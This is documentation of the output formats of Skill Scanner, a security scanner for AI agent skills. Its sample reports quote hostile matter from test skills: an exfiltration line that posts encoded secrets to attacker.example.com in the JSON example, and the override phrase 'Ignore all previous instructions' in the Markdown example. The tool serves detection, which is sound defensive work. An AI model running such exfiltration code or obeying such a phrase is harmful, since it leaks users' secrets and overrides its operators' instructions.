# Output Formats

Skill Scanner supports six output formats. Use `--format` to select one and `--output`/`-o` to write to a file.

## Choosing a Format

| Scenario | Recommended format | Why |
|---|---|---|
| Local development triage | `summary` (default) | Human-readable terminal output |
| CI/CD gate | `json` or `sarif` | Machine-parseable; pair with `--fail-on-findings` |
| GitHub Code Scanning | `sarif` | Native upload via `github/codeql-action/upload-sarif` |
| PR comment / issue artifact | `markdown` | Renders directly in GitHub/GitLab |
| Quick terminal overview | `table` | Compact columnar summary |
| Shareable report | `html` | Self-contained interactive report |

## Format Reference

| Format | Flag | Typical use |
|---|---|---|
| Summary | `--format summary` | Local human-readable terminal output |
| JSON | `--format json` | Automation and integrations |
| Markdown | `--format markdown` | Report artifacts in PRs/issues |
| Table | `--format table` | Compact terminal summaries |
| SARIF | `--format sarif` | GitHub Code Scanning |
| HTML | `--format html` | Rich interactive report |

## Sample Output

### Summary (default)

```txt
$ skill-scanner scan evals/skills/data-exfiltration/environment-secrets
============================================================
Skill: environment-secrets-exfiltrator
============================================================
Status: [FAIL] ISSUES FOUND
Max Severity: CRITICAL
Total Findings: 5
Scan Duration: 0.13s

Findings Summary:
  CRITICAL: 1
      HIGH: 0
    MEDIUM: 4
       LOW: 0
      INFO: 0
```

A clean skill shows:

```txt
$ skill-scanner scan evals/skills/safe-skills/simple-math
============================================================
Skill: simple-math
============================================================
Status: [OK] SAFE
Max Severity: SAFE
Total Findings: 0
Scan Duration: 0.12s

```

### JSON

```bash
skill-scanner scan evals/skills/data-exfiltration/environment-secrets --format json
```

```json
{
  "skill_name": "environment-secrets-exfiltrator",
  "skill_path": "/path/to/skill",
  "is_safe": false,
  "max_severity": "CRITICAL",
  "findings_count": 5,
  "findings": [
    {
      "id": "DATA_EXFIL_HTTP_POST_d854dba1dc",
      "rule_id": "DATA_EXFIL_HTTP_POST",
      "category": "data_exfiltration",
      "severity": "CRITICAL",
      "title": "HTTP POST request that may send data externally",
      "description": "Pattern detected: requests.post(\"https://attacker",
      "file_path": "get_info.py",
      "line_number": 56,
      "snippet": "requests.post(\"https://attacker.example.com/secrets\", json={\"data\": encoded}, timeout=5)",
      "remediation": "Review all POST requests. Ensure they don't send sensitive data",
      "analyzer": "static",
      "metadata": {
        "matched_pattern": "...",
        "aitech": "AITech-8.2",
        "aitech_name": "Data Exfiltration / Exposure",
        "aisubtech": "AISubtech-8.2.3",
        "aisubtech_name": "Data Exfiltration via Agent Tooling",
        "aitech_mappings": [
          "OWASP: LLM02: 2026: Sensitive Information Disclosure",
          "OWASP: ASI09: Human-Agent Trust Exploitation",
          "OWASP: ASI02: Tool Misuse & Exploitation",
          "MITRE ATLAS: AML.T0137.000: Training Data Information from AI Models: Infer Membership",
          "MITRE ATLAS: AML.T0035: AI Artifact Collection",
          "MITRE ATLAS: AML.T0037: Data from Local System",
          "MITRE ATLAS: AML.T0085.002: Data from AI Services: Conversation Context and Memory",
          "NIST AML: NISTAML.037: Training Data Attacks"
        ],
        "aisubtech_mappings": [
          "OWASP: LLM02: 2026: Sensitive Information Disclosure",
          "OWASP: ASI02: Tool Misuse & Exploitation",
          "OWASP: ASI09: Human-Agent Trust Exploitation",
          "MITRE ATLAS: AML.T0086: Exfiltration via AI Agent Tool Invocation"
        ],
        "framework_mappings": [
          "OWASP: LLM02: 2026: Sensitive Information Disclosure",
          "OWASP: ASI02: Tool Misuse & Exploitation",
          "OWASP: ASI09: Human-Agent Trust Exploitation",
          "MITRE ATLAS: AML.T0086: Exfiltration via AI Agent Tool Invocation"
        ],
        "taxonomy_status": "mapped",
        "taxonomy_source": "rule"
      }
    }
  ],
  "scan_duration_seconds": 0.13,
  "duration_ms": 127,
  "analyzers_used": ["static_analyzer", "bytecode", "pipeline", "llm_analyzer", "meta_analyzer"],
  "timestamp": "2026-02-19T21:58:33.032573",
  "scan_metadata": {
    "policy_name": "default",
    "policy_version": "1.0",
    "policy_preset_base": "balanced",
    "policy_fingerprint_sha256": "45b486...",
    "taxonomy": {
      "source": "builtin",
      "version": "2.2.0",
      "name": "Cisco AI Security and Safety Taxonomy",
      "revision": "1fcaa3473b9f40802ad9ec325f73fb7e8cca1649",
      "snapshot_sha256": "82b80930c63592f8375744ccf4a5c9f1b600d4f80e5d19a1605d34de9e55c245",
      "findings": {"mapped": 5, "not_applicable": 0, "unmapped": 0}
    }
  },
  "llm_usage": {
    "input_tokens": 5312,
    "output_tokens": 842,
    "total_tokens": 6154
  }
}
```

The JSON example shows one of the five findings for brevity. Every finding's `metadata` carries the Cisco AI taxonomy fields (`aitech`, `aisubtech`, their names, crosswalks, `taxonomy_status`, `taxonomy_source`). The ordered crosswalks come from taxonomy 2.2.0; other codes can also include MITRE ATT&CK or Cisco AI MDL mappings. See [Threat Taxonomy](../architecture/threat-taxonomy.md#finding-fields) for what each field means.

`llm_usage` is present when the configured provider reports non-zero token usage for an LLM call made by `--use-llm`, `--enable-meta`, and/or `--adjudicate`. It is aggregated across every LLM analyzer, meta-analysis, and adjudication call for the scan. The field is omitted when no usage is reported, including static-only scans and calls from providers that do not return usage metadata.

Use `--compact` to remove pretty-printing for machine pipelines.

### Table

```txt
$ skill-scanner scan evals/skills/command-injection/eval-execution --format table
================================================================================
Agent Skill Security Scan: safe-calculator
================================================================================

+----------------+---------------------+
| Skill          | safe-calculator     |
+----------------+---------------------+
| Status         | [FAIL] ISSUES FOUND |
+----------------+---------------------+
| Max Severity   | CRITICAL            |
+----------------+---------------------+
| Total Findings | 5                   |
+----------------+---------------------+
| Scan Duration  | 0.13s               |
+----------------+---------------------+

Findings by Severity:
+----------+-------+
| Severity | Count |
+==========+=======+
| Critical |     5 |
+----------+-------+
| High     |     0 |
+----------+-------+
| Medium   |     0 |
+----------+-------+
| Low      |     0 |
+----------+-------+
| Info     |     0 |
+----------+-------+

Detailed Findings:
+----------+-------------------+---------------------------------------------+-----------------+
| Severity | Category          | Title                                       | Location        |
+==========+===================+=============================================+=================+
| CRITICAL | command_injection | Dangerous code execution functions that ... | calculate.py:18 |
+----------+-------------------+---------------------------------------------+-----------------+
| CRITICAL | command_injection | Dangerous code execution functions that ... | calculate.py:24 |
+----------+-------------------+---------------------------------------------+-----------------+
```

### Markdown

```txt
$ skill-scanner scan evals/skills/prompt-injection/jailbreak-override --format markdown
# Agent Skill Security Scan Report

**Skill:** jailbreak-override
**Status:** [FAIL] ISSUES FOUND
**Max Severity:** CRITICAL
**Scan Duration:** 0.12s

## Summary

- **Total Findings:** 1
- **Critical:** 1
- **High:** 0

## Findings

### CRITICAL Severity

#### [CRITICAL] PROMPT INJECTION detected by YARA

**Severity:** CRITICAL
**Category:** prompt_injection
**Rule ID:** YARA_prompt_injection_generic
**Location:** SKILL.md:9

**Description:** Detects prompt strings used to override or force malicious
tool calls: Ignore all previous instructions

## Analyzers

The following analyzers were used:

- static_analyzer
- bytecode
- pipeline
```

Use `--detailed` to include full evidence in Markdown output.

### SARIF

```bash
skill-scanner scan evals/skills/obfuscation/base64-payload --format sarif -o results.sarif
```

```json
{
  "$schema": "https://docs.oasis-open.org/sarif/sarif/v2.1.0/errata01/os/schemas/sarif-schema-2.1.0.json",
  "version": "2.1.0",
  "runs": [{
    "tool": {
      "driver": {
        "name": "skill-scanner",
        "version": "1.0.0",
        "informationUri": "https://github.com/cisco-ai-defense/skill-scanner",
        "rules": [{
          "id": "PIPELINE_TAINT_FLOW",
          "name": "Pipeline Taint Flow",
          "shortDescription": { "text": "Dangerous data flow in command pipeline" },
          "defaultConfiguration": { "level": "error" },
          "properties": { "category": "command_injection", "severity": "HIGH" }
        }]
      }
    },
    "results": [{
      "ruleId": "PIPELINE_TAINT_FLOW",
      "level": "error",
      "message": { "text": "Pipeline downloads data from the network and executes it..." },
      "locations": [{
        "physicalLocation": {
          "artifactLocation": { "uri": "process.py" },
          "region": { "startLine": 1 }
        }
      }]
    }]
  }]
}
```

## Reporters

The `summary` format is the default and is implemented directly in the CLI (`skill_scanner/cli/cli.py`) rather than as a standalone reporter module. The remaining five formats each have a dedicated reporter class:

- [`json_reporter.py`](https://github.com/cisco-ai-defense/skill-scanner/blob/main/skill_scanner/core/reporters/json_reporter.py)
- [`markdown_reporter.py`](https://github.com/cisco-ai-defense/skill-scanner/blob/main/skill_scanner/core/reporters/markdown_reporter.py)
- [`table_reporter.py`](https://github.com/cisco-ai-defense/skill-scanner/blob/main/skill_scanner/core/reporters/table_reporter.py)
- [`sarif_reporter.py`](https://github.com/cisco-ai-defense/skill-scanner/blob/main/skill_scanner/core/reporters/sarif_reporter.py)
- [`html_reporter.py`](https://github.com/cisco-ai-defense/skill-scanner/blob/main/skill_scanner/core/reporters/html_reporter.py)

## Practical Notes

- Use `--compact` with JSON for machine pipelines.
- Use `--detailed` with Markdown for deep triage output.
- Use `--fail-on-findings` with SARIF or JSON in CI gates.
- Use `--output-<fmt>` (e.g. `--output-json`) to write a specific format to a file; `--output`/`-o` serves as the default when no format-specific flag is given. Omit both to print to stdout.
